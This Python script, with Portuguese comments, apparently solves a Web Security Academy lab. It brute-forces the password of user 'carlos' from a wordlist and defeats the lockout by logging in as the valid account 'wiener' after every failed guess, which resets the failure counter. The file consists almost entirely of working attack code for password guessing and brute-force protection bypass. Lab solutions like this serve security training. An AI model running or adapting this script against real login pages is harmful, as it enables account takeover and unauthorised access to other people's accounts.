import os
import requests
import time

LAB = os.getenv("LAB_URL", "https://YOUR-LAB.web-security-academy.net")

WORDLIST = "senhas.txt"

session = requests.Session()

def login(username, password):
    response = session.post(
        f"{LAB}/login",
        data={
            "username": username,
            "password": password
        },
        allow_redirects=False,
        timeout=15
    )

    return response


def blocked(response):
    return "too many incorrect login attempts" in response.text.lower()


# Inicializa a sessão
print("[*] Inicializando sessão...")
session.get(f"{LAB}/login", timeout=15)

# Confirma as credenciais legítimas
print("[*] Validando Wiener...")

response = login("wiener", "peter")

if response.status_code != 302:
    print("[!] Não foi possível autenticar Wiener.")
    print("[!] Verifique se o laboratório está ativo.")
    raise SystemExit

print("[+] Wiener autenticado com sucesso!")

# Carrega a wordlist
with open(WORDLIST, "r", encoding="utf-8") as arquivo:
    senhas = [linha.strip() for linha in arquivo if linha.strip()]

print(f"[*] Senhas carregadas: {len(senhas)}")

# Testa as senhas
for numero, senha in enumerate(senhas, start=1):

    print(f"\n[{numero}/{len(senhas)}] Testando senha: {senha}")

    response = login("carlos", senha)

    if blocked(response):
        print("[!] Bloqueio detectado. Interrompendo.")
        break

    if response.status_code == 302:
        destino = response.headers.get("Location", "")

        if "id=carlos" in destino:
            print("\n[+] SENHA ENCONTRADA!")
            print(f"[+] Usuário: carlos")
            print(f"[+] Senha: {senha}")
            break

    print("[-] Senha incorreta.")

    # Autenticação legítima para resetar o contador
    time.sleep(1)

    reset = login("wiener", "peter")

    if blocked(reset):
        print("[!] Wiener também foi bloqueado.")
        print("[!] Interrompendo execução.")
        break

    if reset.status_code != 302:
        print("[!] Falha ao autenticar Wiener.")
        print("[!] Interrompendo execução.")
        break

    print("[+] Contador reiniciado pelo login legítimo.")

else:
    print("\n[*] Wordlist finalizada.")
    print("[*] Nenhuma senha encontrada.")
